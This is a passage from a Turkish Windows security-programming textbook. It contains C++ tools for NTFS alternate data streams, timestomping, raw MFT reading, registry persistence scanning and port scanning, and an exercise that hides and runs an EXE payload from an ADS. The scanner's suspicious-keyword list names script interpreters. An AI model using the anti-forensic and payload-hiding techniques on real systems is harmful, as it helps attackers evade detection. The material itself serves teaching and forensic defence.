    // İlk sonuç her zaman ::$DATA (varsayılan stream = dosyanın kendisi)
    std::wstring widePath(filePath.begin(), filePath.end());
    HANDLE hFind = FindFirstStreamW(
        widePath.c_str(),
        FindStreamInfoStandard,
        &streamData,
        0
    );
    
    if (hFind == INVALID_HANDLE_VALUE) return streams;
    
    do {
        StreamInfo si;
        si.name = streamData.cStreamName;
        si.size = streamData.StreamSize;
        streams.push_back(si);
    } while (FindNextStreamW(hFind, &streamData));
    
    FindClose(hFind);
    return streams;
}

// ── Dizin tarama: Tüm dosyalardaki ADS'leri bul ──
void ScanDirectoryForADS(const std::string& dirPath) {
    std::cout << "\n=== ADS Taramasi: " << dirPath << " ===\n" << std::endl;
    
    int totalFiles = 0, filesWithADS = 0, totalADS = 0;
    
    for (auto& entry : fs::recursive_directory_iterator(dirPath, 
              fs::directory_options::skip_permission_denied)) {
        if (!entry.is_regular_file()) continue;
        totalFiles++;
        
        auto streams = ListADS(entry.path().string());
        
        // İlk stream (::$DATA) varsayılan stream, onu sayma
        // ADS = 2. stream'den itibaren
        if (streams.size() > 1) {
            filesWithADS++;
            std::cout << "[ADS] " << entry.path().string() << std::endl;
            
            for (size_t i = 1; i < streams.size(); i++) {
                std::wcout << L"      Stream: " << streams[i].name
                           << L" (" << streams[i].size.QuadPart 
                           << L" byte)" << std::endl;
                totalADS++;
            }
        }
    }
    
    std::cout << "\n--- Tarama Sonucu ---" << std::endl;
    std::cout << "Taranan dosya    : " << totalFiles << std::endl;
    std::cout << "ADS'li dosya     : " << filesWithADS << std::endl;
    std::cout << "Toplam gizli ADS : " << totalADS << std::endl;
}

int main(int argc, char* argv[]) {
    std::cout << "=== ADS Toolkit ===" << std::endl;
    
    if (argc < 2) {
        std::cout << "Kullanim:" << std::endl;
        std::cout << "  " << argv[0] << " write <dosya> <stream_adi> <veri>" << std::endl;
        std::cout << "  " << argv[0] << " read <dosya> <stream_adi>" << std::endl;
        std::cout << "  " << argv[0] << " list <dosya>" << std::endl;
        std::cout << "  " << argv[0] << " scan <dizin>" << std::endl;
        std::cout << "\nOrnek:" << std::endl;
        std::cout << "  " << argv[0] << " write test.txt secret \"Gizli veri!\"" << std::endl;
        std::cout << "  " << argv[0] << " scan C:\\Users" << std::endl;
        return 1;
    }
    
    std::string cmd = argv[1];
    
    if (cmd == "write" && argc >= 5) {
        WriteADS(argv[2], argv[3], argv[4]);
        
    } else if (cmd == "read" && argc >= 4) {
        std::string data = ReadADS(argv[2], argv[3]);
        if (!data.empty()) {
            std::cout << "[+] ADS icerigi: " << data << std::endl;
        } else {
            std::cout << "[-] ADS bulunamadi veya bos." << std::endl;
        }
        
    } else if (cmd == "list" && argc >= 3) {
        auto streams = ListADS(argv[2]);
        std::cout << "\n" << argv[2] << " stream'leri:" << std::endl;
        for (auto& s : streams) {
            std::wcout << L"  " << s.name << L" (" 
                       << s.size.QuadPart << L" byte)" << std::endl;
        }
        
    } else if (cmd == "scan" && argc >= 3) {
        ScanDirectoryForADS(argv[2]);
    }
    
    return 0;
}
```

> **Zone.Identifier ADS:** Windows, internetten indirilen her dosyaya `Zone.Identifier` ADS'i ekler. İçinde `ZoneId=3` (internet) yazar. Bu yüzden dosyayı açtığınızda "Bu dosya güvenilir olmayabilir" uyarısı çıkar. Malware bazen bu ADS'i silerek uyarıyı kaldırır.

---

## 16.3 — 🏭 Proje: Timestomping — Dosya Zaman Damgası Manipülasyonu

Bu teknik forensic analizde en çok karşılaşılan anti-forensic yöntemlerden biridir. Bir dosyanın oluşturulma/değiştirilme zamanını istediğiniz tarihe ayarlarsınız:

```cpp
// timestomper.cpp
// Derleme: cl /EHsc /W4 /std:c++17 timestomper.cpp
//
// Dosyanın zaman damgalarını değiştirir (timestomping).
// Forensic perspektif: Bu tekniği tespit etmek için
// $STANDARD_INFORMATION ve $FILE_NAME zaman damgalarını karşılaştırın.
// SetFileTime sadece $SI'ı değiştirir, $FN'i değiştirmez!

#include <Windows.h>
#include <iostream>
#include <string>
#include <iomanip>

// SYSTEMTIME'ı FILETIME'a çevir
FILETIME MakeFileTime(int year, int month, int day, 
                       int hour, int minute, int second) {
    SYSTEMTIME st{};
    st.wYear = year;
    st.wMonth = month;
    st.wDay = day;
    st.wHour = hour;
    st.wMinute = minute;
    st.wSecond = second;
    
    FILETIME ft;
    SystemTimeToFileTime(&st, &ft);
    return ft;
}

// FILETIME'ı okunabilir stringe çevir
std::string FileTimeToString(const FILETIME& ft) {
    SYSTEMTIME st;
    FileTimeToSystemTime(&ft, &st);
    
    char buf[64];
    sprintf_s(buf, "%04d-%02d-%02d %02d:%02d:%02d",
              st.wYear, st.wMonth, st.wDay,
              st.wHour, st.wMinute, st.wSecond);
    return buf;
}

// Mevcut zaman damgalarını göster
void ShowTimestamps(const std::string& path) {
    WIN32_FILE_ATTRIBUTE_DATA data;
    if (!GetFileAttributesExA(path.c_str(), GetFileExInfoStandard, &data)) {
        std::cerr << "Dosya bulunamadi!" << std::endl;
        return;
    }
    
    std::cout << "  Olusturma  : " << FileTimeToString(data.ftCreationTime) << std::endl;
    std::cout << "  Degistirme : " << FileTimeToString(data.ftLastWriteTime) << std::endl;
    std::cout << "  Erisim     : " << FileTimeToString(data.ftLastAccessTime) << std::endl;
}

int main(int argc, char* argv[]) {
    std::cout << "=== Timestomper ===" << std::endl;
    
    if (argc < 2) {
        std::cout << "Kullanim: " << argv[0] << " <dosya> [hedef_tarih]" << std::endl;
        std::cout << "  hedef_tarih formati: YYYY-MM-DD" << std::endl;
        std::cout << "  Belirtilmezse mevcut zaman damgalarini gosterir." << std::endl;
        std::cout << "\nOrnek: " << argv[0] << " malware.exe 2020-01-15" << std::endl;
        return 1;
    }
    
    std::string filePath = argv[1];
    
    // Mevcut damgaları göster
    std::cout << "\n--- Onceki Zaman Damgalari ---" << std::endl;
    ShowTimestamps(filePath);
    
    if (argc < 3) return 0;
    
    // Hedef tarihi parse et
    int year, month, day;
    sscanf_s(argv[2], "%d-%d-%d", &year, &month, &day);
    
    // Dosyayı aç (WRITE_ATTRIBUTES izni gerekli)
    HANDLE hFile = CreateFileA(
        filePath.c_str(),
        FILE_WRITE_ATTRIBUTES,  // Sadece attribute değiştirme izni
        FILE_SHARE_READ, nullptr,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        nullptr
    );
    
    if (hFile == INVALID_HANDLE_VALUE) {
        std::cerr << "Dosya acilamadi: " << GetLastError() << std::endl;
        return 1;
    }
    
    // Tüm zaman damgalarını hedef tarihe ayarla
    FILETIME targetTime = MakeFileTime(year, month, day, 12, 0, 0);
    
    // SetFileTime: Dosyanın zaman damgalarını değiştir
    // NULL geçilen parametreler değiştirilmez
    BOOL ok = SetFileTime(hFile, &targetTime, &targetTime, &targetTime);
    CloseHandle(hFile);
    
    if (ok) {
        std::cout << "\n--- Yeni Zaman Damgalari ---" << std::endl;
        ShowTimestamps(filePath);
        
        std::cout << "\n[!] FORENSIC NOT:" << std::endl;
        std::cout << "    SetFileTime sadece $STANDARD_INFORMATION'i degistirir." 
                  << std::endl;
        std::cout << "    $FILE_NAME attribute'undaki zaman damgalari degismez!" 
                  << std::endl;
        std::cout << "    Forensic araclar (MFTECmd) $SI ve $FN'i karsilastirarak" 
                  << std::endl;
        std::cout << "    timestomping tespiti yapar. Uyumsuzluk = manipulasyon!" 
                  << std::endl;
    } else {
        std::cerr << "SetFileTime basarisiz: " << GetLastError() << std::endl;
    }
    
    return 0;
}
```

---

## 16.4 — 🏭 Proje: Raw Disk MFT Reader — Dosya Sistemi Bypass ile MFT Okuma

Bu proje, Windows API'lerini (FindFirstFile, GetFileAttributes) **kullanmadan** doğrudan diski okuyarak MFT kayıtlarını parse eder. Forensic araçların (Autopsy, FTK) temel çalışma yöntemidir:

```cpp
// mft_reader.cpp
// Derleme: cl /EHsc /W4 /std:c++17 mft_reader.cpp
// Kullanım: YÖNETİCİ OLARAK ÇALIŞTIR (raw disk erişimi için)
//
// NTFS volume'un MFT kayıtlarını doğrudan diskten okur.
// Windows dosya sistemi API'lerini bypass eder.
// Gizli/silinmiş dosyalar bile görülebilir!

#include <Windows.h>
#include <iostream>
#include <iomanip>
#include <cstring>
#include <vector>

#pragma pack(push, 1)

// NTFS Boot Sector (VBR) — ilk 512 byte
struct NTFS_BOOT_SECTOR {
    BYTE  Jump[3];
    CHAR  OemId[8];           // "NTFS    "
    WORD  BytesPerSector;     // Genellikle 512
    BYTE  SectorsPerCluster;  // Genellikle 8 (4 KB cluster)
    BYTE  Reserved1[7];
    BYTE  MediaDescriptor;
    BYTE  Reserved2[2];
    WORD  SectorsPerTrack;
    WORD  NumberOfHeads;
    DWORD HiddenSectors;
    BYTE  Reserved3[8];
    LONGLONG TotalSectors;
    LONGLONG MftStartCluster;  // ★ $MFT'nin başladığı cluster ★
    LONGLONG Mft2StartCluster; // $MFTMirr
    CHAR  ClustersPerMftRecord; // MFT kayıt boyutu (negatifse 2^|n|)
    BYTE  Reserved4[3];
    CHAR  ClustersPerIndexBuffer;
    BYTE  Reserved5[3];
    LONGLONG VolumeSerialNumber;
};

// MFT Record Header
struct MFT_RECORD_HEADER {
    CHAR  Signature[4];       // "FILE"
    WORD  UpdateSequenceOffset;
    WORD  UpdateSequenceSize;
    LONGLONG LogSequenceNumber;
    WORD  SequenceNumber;
    WORD  HardLinkCount;
    WORD  FirstAttributeOffset; // ★ İlk attribute'un offset'i ★
    WORD  Flags;              // 0x01=In Use, 0x02=Directory
    DWORD UsedSize;
    DWORD AllocatedSize;
    LONGLONG BaseRecord;
    WORD  NextAttributeId;
};

// NTFS Attribute Header (ortak kısım)
struct NTFS_ATTRIBUTE_HEADER {
    DWORD AttributeType;      // 0x10=$SI, 0x30=$FN, 0x80=$DATA
    DWORD Length;              // Toplam attribute boyutu
    BYTE  NonResident;         // 0=resident, 1=non-resident
    BYTE  NameLength;          // Attribute adı uzunluğu (ADS için)
    WORD  NameOffset;
    WORD  Flags;
    WORD  AttributeId;
    
    // Resident ise:
    DWORD ValueLength;         // Veri boyutu
    WORD  ValueOffset;         // Verinin başlangıç offset'i
};

// $FILE_NAME attribute (tip 0x30) — resident veri kısmı
struct FILE_NAME_ATTRIBUTE {
    LONGLONG ParentDirectory;  // Parent dizinin MFT referansı
    LONGLONG CreationTime;     // ★ $FN zaman damgası ★
    LONGLONG ModificationTime;
    LONGLONG MftModificationTime;
    LONGLONG AccessTime;
    LONGLONG AllocatedSize;
    LONGLONG RealSize;
    DWORD Flags;
    DWORD Reparse;
    BYTE  FileNameLength;      // Karakter sayısı (byte değil!)
    BYTE  FileNameNamespace;   // 0=POSIX, 1=Win32, 2=DOS, 3=Win32&DOS
    WCHAR FileName[1];         // Unicode dosya adı (değişken boyut)
};

#pragma pack(pop)

// Windows FILETIME'ı okunabilir stringe çevir
std::string NtfsTimeToString(LONGLONG ntfsTime) {
    FILETIME ft;
    ft.dwLowDateTime = static_cast<DWORD>(ntfsTime & 0xFFFFFFFF);
    ft.dwHighDateTime = static_cast<DWORD>(ntfsTime >> 32);
    
    SYSTEMTIME st;
    FileTimeToSystemTime(&ft, &st);
    
    char buf[64];
    sprintf_s(buf, "%04d-%02d-%02d %02d:%02d:%02d",
              st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond);
    return buf;
}

int main() {
    std::cout << "=== Raw MFT Reader ===" << std::endl;
    
    // ── 1. Volume'u raw olarak aç ──
    // \\\\.\\C: → C: volume'una ham erişim (dosya sistemi bypass)
    HANDLE hVolume = CreateFileA(
        "\\\\.\\C:",
        GENERIC_READ,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        nullptr,
        OPEN_EXISTING,
        0, nullptr
    );
    
    if (hVolume == INVALID_HANDLE_VALUE) {
        std::cerr << "[-] Volume acilamadi! Yonetici olarak calistirin." << std::endl;
        return 1;
    }
    
    // ── 2. Boot sector'ü oku ──
    NTFS_BOOT_SECTOR bs;
    DWORD bytesRead;
    ReadFile(hVolume, &bs, sizeof(bs), &bytesRead, nullptr);
    
    if (strncmp(bs.OemId, "NTFS", 4) != 0) {
        std::cerr << "[-] Bu bir NTFS volume degil!" << std::endl;
        CloseHandle(hVolume);
        return 1;
    }
    
    DWORD bytesPerCluster = bs.BytesPerSector * bs.SectorsPerCluster;
    
    // MFT kayıt boyutunu hesapla
    DWORD mftRecordSize;
    if (bs.ClustersPerMftRecord > 0) {
        mftRecordSize = bs.ClustersPerMftRecord * bytesPerCluster;
    } else {
        mftRecordSize = 1 << (-bs.ClustersPerMftRecord); // 2^|n|
    }
    
    LONGLONG mftOffset = bs.MftStartCluster * bytesPerCluster;
    
    std::cout << "[+] NTFS Volume Bilgileri:" << std::endl;
    std::cout << "    Sektor boyutu     : " << bs.BytesPerSector << std::endl;
    std::cout << "    Cluster boyutu    : " << bytesPerCluster << std::endl;
    std::cout << "    MFT baslangic     : cluster " << bs.MftStartCluster
              << " (offset 0x" << std::hex << mftOffset << ")" << std::endl;
    std::cout << "    MFT kayit boyutu  : " << std::dec << mftRecordSize << std::endl;
    
    // ── 3. MFT kayıtlarını oku ──
    LARGE_INTEGER seekPos;
    seekPos.QuadPart = mftOffset;
    SetFilePointerEx(hVolume, seekPos, nullptr, FILE_BEGIN);
    
    std::cout << "\n--- Ilk 100 MFT Kaydi ---\n" << std::endl;
    std::cout << std::left
              << std::setw(6) << "#"
              << std::setw(6) << "FLAGS"
              << std::setw(35) << "DOSYA ADI"
              << std::setw(22) << "OLUSTURMA ZAMANI"
              << "BOYUT" << std::endl;
    std::cout << std::string(85, '-') << std::endl;
    
    std::vector<BYTE> recordBuf(mftRecordSize);
    
    for (int i = 0; i < 100; i++) {
        ReadFile(hVolume, recordBuf.data(), mftRecordSize, &bytesRead, nullptr);
        
        auto* header = reinterpret_cast<MFT_RECORD_HEADER*>(recordBuf.data());
        
        // "FILE" imzası kontrolü
        if (strncmp(header->Signature, "FILE", 4) != 0) continue;
        
        // Kullanımda mı?
        bool inUse = (header->Flags & 0x01) != 0;
        bool isDir = (header->Flags & 0x02) != 0;
        
        // Attribute'ları tara
        WORD offset = header->FirstAttributeOffset;
        std::wstring fileName;
        std::string createTime;
        LONGLONG fileSize = 0;
        
        while (offset < header->UsedSize - 8) {
            auto* attr = reinterpret_cast<NTFS_ATTRIBUTE_HEADER*>(
                recordBuf.data() + offset
            );
            
            if (attr->AttributeType == 0xFFFFFFFF) break; // End marker
            if (attr->Length == 0) break;
            
            if (attr->AttributeType == 0x30 && !attr->NonResident) {
                // $FILE_NAME attribute
                auto* fnAttr = reinterpret_cast<FILE_NAME_ATTRIBUTE*>(
                    recordBuf.data() + offset + attr->ValueOffset
                );
                
                // Namespace 2 (DOS 8.3) olanı atla, uzun adı al
                if (fnAttr->FileNameNamespace != 2) {
                    fileName = std::wstring(fnAttr->FileName, fnAttr->FileNameLength);
                    createTime = NtfsTimeToString(fnAttr->CreationTime);
                    fileSize = fnAttr->RealSize;
                }
            }
            
            offset += attr->Length;
        }
        
        if (!fileName.empty()) {
            std::string flags;
            if (!inUse) flags += "DEL ";
            if (isDir) flags += "DIR";
            else flags += "FIL";
            
            std::wcout << std::left << std::setw(6) << i
                       << std::setw(6) << std::wstring(flags.begin(), flags.end())
                       << std::setw(35) << fileName
                       << std::setw(22) << std::wstring(createTime.begin(), createTime.end())
                       << fileSize << std::endl;
        }
    }
    
    CloseHandle(hVolume);
    return 0;
}
```

---

## 16.5 — Windows Registry Internals

### 🏘️ Köylü Mantığı

Registry, Windows'un "beyin hafızası"dır. İşletim sistemi ayarları, program konfigürasyonları, kullanıcı tercihleri, servis tanımları — hepsi burada tutulur. Bir malware kendini sisteme kalıcı olarak yerleştirmek istiyorsa (persistence), büyük ihtimalle Registry'ye bir şey yazar.

### 🔬 Registry Yapısı (Kompakt)

```
HKEY_LOCAL_MACHINE (HKLM)  → Sistem geneli ayarlar
├── SYSTEM    → Servisler, driver'lar, boot konfigürasyonu
├── SOFTWARE  → Yüklü programlar, Windows ayarları
├── SAM       → Kullanıcı hesapları (şifreler hash olarak)
└── SECURITY  → Güvenlik politikaları

HKEY_CURRENT_USER (HKCU)   → Mevcut kullanıcıya özel
├── SOFTWARE  → Kullanıcı program ayarları
├── Environment → Kullanıcı ortam değişkenleri
└── Volatile Environment → Oturum bazlı değişkenler
```

**Hive dosyaları:**

| Hive | Dosya Konumu |
|------|-------------|
| SYSTEM | `C:\Windows\System32\config\SYSTEM` |
| SOFTWARE | `C:\Windows\System32\config\SOFTWARE` |
| SAM | `C:\Windows\System32\config\SAM` |
| NTUSER.DAT | `C:\Users\<kullanıcı>\NTUSER.DAT` |

---

## 16.6 — 🏭 Proje: Registry Persistence Scanner — Kalıcılık Tespiti

Malware'ın en yaygın persistence yöntemlerini tarayan bir araç:

```cpp
// persistence_scanner.cpp
// Derleme: cl /EHsc /W4 /std:c++17 persistence_scanner.cpp
//
// Windows Registry'deki bilinen persistence (kalıcılık) konumlarını tarar.
// Her konumdaki değerleri listeler ve şüpheli girişleri işaretler.
//
// Bu araç, MITRE ATT&CK T1547.001 (Boot/Logon Autostart) tespiti yapar.

#include <Windows.h>
#include <iostream>
#include <string>
#include <vector>
#include <iomanip>

struct PersistenceLocation {
    const char* description;
    HKEY hive;
    const char* hiveName;
    const char* subKey;
};

// Bilinen persistence Registry konumları
std::vector<PersistenceLocation> GetPersistenceLocations() {
    return {
        {"Startup Programs (Current User)", HKEY_CURRENT_USER, "HKCU",
         "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"},
        {"Startup Programs (All Users)", HKEY_LOCAL_MACHINE, "HKLM",
         "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"},
        {"RunOnce (Current User)", HKEY_CURRENT_USER, "HKCU",
         "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce"},
        {"RunOnce (All Users)", HKEY_LOCAL_MACHINE, "HKLM",
         "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce"},
        {"Winlogon Shell", HKEY_LOCAL_MACHINE, "HKLM",
         "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon"},
        {"Winlogon Userinit", HKEY_LOCAL_MACHINE, "HKLM",
         "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon"},
        {"Services (AutoStart)", HKEY_LOCAL_MACHINE, "HKLM",
         "SYSTEM\\CurrentControlSet\\Services"},
        {"Image File Execution Options (Debugger hijack)", HKEY_LOCAL_MACHINE, "HKLM",
         "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options"},
        {"AppInit_DLLs (DLL injection)", HKEY_LOCAL_MACHINE, "HKLM",
         "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows"},
        {"Scheduled Tasks (COM hijack)", HKEY_LOCAL_MACHINE, "HKLM",
         "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Schedule\\TaskCache\\Tree"},
    };
}

// Registry key'deki tüm değerleri oku ve göster
void ScanRegistryKey(HKEY hive, const char* subKey, const char* desc,
                      int& totalEntries, int& suspiciousEntries) {
    HKEY hKey;
    LONG result = RegOpenKeyExA(hive, subKey, 0, KEY_READ, &hKey);
    
    if (result != ERROR_SUCCESS) return; // Key yok veya erişim yok
    
    char valueName[512];
    BYTE valueData[2048];
    DWORD valueNameLen, valueDataLen, valueType;
    DWORD index = 0;
    
    bool headerPrinted = false;
    
    while (true) {
        valueNameLen = sizeof(valueName);
        valueDataLen = sizeof(valueData);
        
        result = RegEnumValueA(hKey, index, valueName, &valueNameLen,
                                nullptr, &valueType, valueData, &valueDataLen);
        
        if (result != ERROR_SUCCESS) break;
        
        if (!headerPrinted) {
            std::cout << "\n[*] " << desc << std::endl;
            std::cout << "    Key: " << subKey << std::endl;
            headerPrinted = true;
        }
        
        totalEntries++;
        
        std::string dataStr;
        if (valueType == REG_SZ || valueType == REG_EXPAND_SZ) {
            dataStr = std::string(reinterpret_cast<char*>(valueData));
        } else {
            dataStr = "(binary/dword veri)";
        }
        
        // Şüpheli göstergeler
        bool suspicious = false;
        std::string reason;
        
        // cmd.exe, powershell, wscript, mshta — script çalıştırma
        if (dataStr.find("cmd") != std::string::npos ||
            dataStr.find("powershell") != std::string::npos ||
            dataStr.find("wscript") != std::string::npos ||
            dataStr.find("mshta") != std::string::npos) {
            suspicious = true;
            reason = "Script yorumlayici";
        }
        
        // Temp veya AppData yolları — olağandışı konum
        if (dataStr.find("\\Temp\\") != std::string::npos ||
            dataStr.find("\\tmp\\") != std::string::npos) {
            suspicious = true;
            reason = "Temp dizini";
        }
        
        // Base64 benzeri uzun string
        if (dataStr.length() > 200) {
            suspicious = true;
            reason = "Asiniri uzun deger";
        }
        
        if (suspicious) {
            std::cout << "    ⚠ [SUPHE] " << valueName << std::endl;
            std::cout << "              " << dataStr.substr(0, 120) << std::endl;
            std::cout << "              Neden: " << reason << std::endl;
            suspiciousEntries++;
        } else {
            std::cout << "    [OK]    " << valueName << " = " 
                      << dataStr.substr(0, 80) << std::endl;
        }
        
        index++;
    }
    
    RegCloseKey(hKey);
}

int main() {
    std::cout << "=== Registry Persistence Scanner ===" << std::endl;
    std::cout << "MITRE ATT&CK: T1547.001, T1546, T1574\n" << std::endl;
    
    auto locations = GetPersistenceLocations();
    int totalEntries = 0, suspiciousEntries = 0;
    
    for (auto& loc : locations) {
        ScanRegistryKey(loc.hive, loc.subKey, loc.description,
                         totalEntries, suspiciousEntries);
    }
    
    std::cout << "\n--- Sonuc ---" << std::endl;
    std::cout << "Taranan konum     : " << locations.size() << std::endl;
    std::cout << "Toplam giris      : " << totalEntries << std::endl;
    std::cout << "Suphe girisleri   : " << suspiciousEntries << std::endl;
    
    if (suspiciousEntries > 0) {
        std::cout << "\n[!] Supheli persistence girisleri tespit edildi!" << std::endl;
        std::cout << "    Manuel inceleme onerilir." << std::endl;
    } else {
        std::cout << "\n[OK] Bilinen persistence konumlarinda anomali yok." << std::endl;
    }
    
    return 0;
}
```

---

## 16.7 — Bölüm Özeti

| Proje | Teknik | Sektörel Karşılık |
|-------|--------|-------------------|
| `ads_toolkit.cpp` | ADS oluşturma/okuma/tarama (FindFirstStreamW) | Forensics, malware gizleme tespiti |
| `timestomper.cpp` | SetFileTime ile zaman damgası manipülasyonu + $SI vs $FN farkı | Anti-forensics / forensic tespit |
| `mft_reader.cpp` | Raw disk I/O ile MFT kayıtlarını doğrudan parse etme | Forensic araç (FTK/Autopsy mantığı) |
| `persistence_scanner.cpp` | 10 Registry persistence konumunu tarama + anomali tespiti | MITRE ATT&CK T1547 tespiti |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "ADS Payload Launcher" (İleri)

- Bir EXE'yi başka bir dosyanın ADS'ine gizle (`report.docx:payload.exe`)
- ADS'ten okunan byte'ları belleğe yaz ve çalıştır (Bölüm 12'deki shellcode executor tekniği)
- ADS'in varlığını `dir /r` ve kendi tarayıcınla doğrula
- Savunma: Bu tekniği tespit eden kural yaz

### Ödev 2: "Timestomp Detector" (İleri)

- `mft_reader.cpp`'yi genişlet: her MFT kaydında `$STANDARD_INFORMATION` ve `$FILE_NAME` zaman damgalarını karşılaştır
- `$SI.CreationTime < $FN.CreationTime` ise → timestomping yapılmış!
- Uyumsuz dosyaları raporla
- Bonus: `$SI` ve `$FN` arasındaki farkı saniye cinsinden göster

### Ödev 3: "Registry Watchdog" (Kısım II Kapanış Projesi Parçası)

- Persistence scanner'ı gerçek zamanlı izlemeye çevir
- `RegNotifyChangeKeyValue` ile kritik key'leri izle
- Değişiklik algılandığında: eski/yeni değeri karşılaştır, konsola uyarı yazdır
- Bölüm 15'teki kernel driver'a entegre et: `CmRegisterCallbackEx` ile kernel seviyesinde izleme

---

*Sonraki Bölüm: **Bölüm 17 — Windows Networking Internals: Winsock, TDI/WFP, TCP/IP Stack ve Raw Socket Programlama***


# BÖLÜM 17: Windows Networking Internals — Winsock, Raw Socket ve TCP/IP Stack

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Ağ programlama, bir bilgisayarı tek başına çalışan bir kutudan, dünyayla konuşan bir organizmaya dönüştürür. Soket yazmayı bilen, interneti kontrol eder."*

---

## 17.0 — Bu Bölümde Ne Öğreneceksin?

- Winsock 2 API'sinin temellerini ve TCP/UDP soket programlamayı
- Windows TCP/IP stack'inin katmanlarını (Winsock → AFD → TDI/WFP → tcpip.sys)
- C++ ile çalışan **port scanner**, **TCP reverse shell**, **packet sniffer** ve **HTTP sunucusu** yazacaksın
- Raw socket ile kendi IP paketlerini oluşturup göndereceksin
- Ağ trafiğini izleyerek şüpheli bağlantıları tespit edeceksin

---

## 17.1 — Windows Ağ Stack'i (Kompakt)

### 🏘️ Köylü Mantığı

Telefon etmek istiyorsun. Telefonu açarsın (socket), numarayı çevirirsin (connect), konuşursun (send/recv), kapatırsın (close). Winsock, Windows'un telefon sistemidir.

### 🔬 Stack Katmanları

```
Kullanıcı Programı
│
├→ Winsock 2 API (ws2_32.dll)     ← socket(), connect(), send(), recv()
│   └→ SPI (Service Provider Interface)
│       └→ MSAFD.dll (Microsoft AFD Provider)
│           └→ AFD.sys (Ancillary Function Driver) ← Kernel'e geçiş
│               └→ TDI / WFP (Transport)
│                   └→ tcpip.sys (TCP/IP Protokol Driver)
│                       └→ NDIS.sys (Network Driver Interface)
│                           └→ NIC Driver (Ağ kartı sürücüsü)
│                               └→ Fiziksel Ağ
```

---

## 17.2 — 🏭 Proje: Multithreaded TCP Port Scanner

Hedef sisteme TCP SYN bağlantısı deneyerek açık portları bulan araç. Gerçek bir pentesting aracının temelini oluşturur:

```cpp
// port_scanner.cpp
// Derleme: cl /EHsc /W4 /std:c++17 port_scanner.cpp ws2_32.lib
//
// Hedef IP'de belirli port aralığını multithreaded olarak tarar.
// Her port için TCP connect denemesi yapar.
// Timeout ile hızlı tarama sağlar.

#include <WinSock2.h>
#include <WS2tcpip.h>
#include <Windows.h>
#include <iostream>
#include <string>
#include <vector>
#include <thread>
#include <mutex>
#include <atomic>
#include <chrono>
#include <map>

#pragma comment(lib, "ws2_32.lib")

std::mutex g_printMutex;
std::atomic<int> g_openCount{0};
std::atomic<int> g_scannedCount{0};

// Bilinen port servisleri
std::map<int, const char*> g_services = {
    {21, "FTP"}, {22, "SSH"}, {23, "Telnet"}, {25, "SMTP"},
    {53, "DNS"}, {80, "HTTP"}, {110, "POP3"}, {135, "RPC"},
    {139, "NetBIOS"}, {143, "IMAP"}, {443, "HTTPS"}, {445, "SMB"},
    {993, "IMAPS"}, {995, "POP3S"}, {1433, "MSSQL"}, {1723, "PPTP"},
    {3306, "MySQL"}, {3389, "RDP"}, {5432, "PostgreSQL"},
    {5900, "VNC"}, {6379, "Redis"}, {8080, "HTTP-Proxy"},
    {8443, "HTTPS-Alt"}, {27017, "MongoDB"}
};

// Tek bir portu tara
void ScanPort(const std::string& targetIp, int port, int timeoutMs) {
    SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (sock == INVALID_SOCKET) return;
    
    // Non-blocking moda geçir (timeout kontrolü için)
    u_long nonBlocking = 1;
    ioctlsocket(sock, FIONBIO, &nonBlocking);
    
    sockaddr_in addr{};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(static_cast<u_short>(port));
    inet_pton(AF_INET, targetIp.c_str(), &addr.sin_addr);
    
    // Non-blocking connect denemesi
    connect(sock, reinterpret_cast<sockaddr*>(&addr), sizeof(addr));
    
    // select() ile bağlantı sonucunu bekle
    fd_set writeSet, errorSet;
    FD_ZERO(&writeSet);
    FD_ZERO(&errorSet);
    FD_SET(sock, &writeSet);
    FD_SET(sock, &errorSet);
    
    timeval timeout;
    timeout.tv_sec = timeoutMs / 1000;
    timeout.tv_usec = (timeoutMs % 1000) * 1000;
    
    int result = select(0, nullptr, &writeSet, &errorSet, &timeout);
    
    if (result > 0 && FD_ISSET(sock, &writeSet)) {
        // Port AÇIK!
        g_openCount++;
        
        // Banner grabbing: porttaki servisin ilk cevabını al
        u_long blocking = 0;
        ioctlsocket(sock, FIONBIO, &blocking); // blocking'e geri dön
        
        // Bazı servisler bağlantı sonrası banner gönderir (SSH, FTP, SMTP)
        char banner[512] = {};
        
        // Kısa timeout ile banner oku
        DWORD recvTimeout = 1000;
        setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, 
                   reinterpret_cast<char*>(&recvTimeout), sizeof(recvTimeout));
        int bannerLen = recv(sock, banner, sizeof(banner) - 1, 0);
        
        // Kontrol karakterlerini temizle
        if (bannerLen > 0) {
            for (int i = 0; i < bannerLen; i++) {
                if (banner[i] == '\r' || banner[i] == '\n') banner[i] = ' ';
                if (banner[i] < 32 && banner[i] != 0) banner[i] = '.';
            }
        }
        
        std::lock_guard<std::mutex> lock(g_printMutex);
        
        auto it = g_services.find(port);
        std::cout << "  [ACIK] Port " << port;
        if (it != g_services.end()) std::cout << " (" << it->second << ")";
        if (bannerLen > 0) std::cout << " — " << banner;
        std::cout << std::endl;
    }
    
    closesocket(sock);
    g_scannedCount++;
}

// Thread havuzu ile port aralığını tara
void ScanRange(const std::string& targetIp, int startPort, int endPort,
                int threadCount, int timeoutMs) {
    std::vector<std::thread> threads;
    std::atomic<int> nextPort{startPort};
    
    auto worker = [&]() {
        while (true) {
            int port = nextPort.fetch_add(1);
            if (port > endPort) break;
            ScanPort(targetIp, port, timeoutMs);
        }
    };
    
    for (int i = 0; i < threadCount; i++) {
        threads.emplace_back(worker);
    }
    
    // İlerleme göstergesi
    int totalPorts = endPort - startPort + 1;
    while (g_scannedCount < totalPorts) {
        {
            std::lock_guard<std::mutex> lock(g_printMutex);
            std::cout << "\r[*] Ilerleme: " << g_scannedCount << "/" 
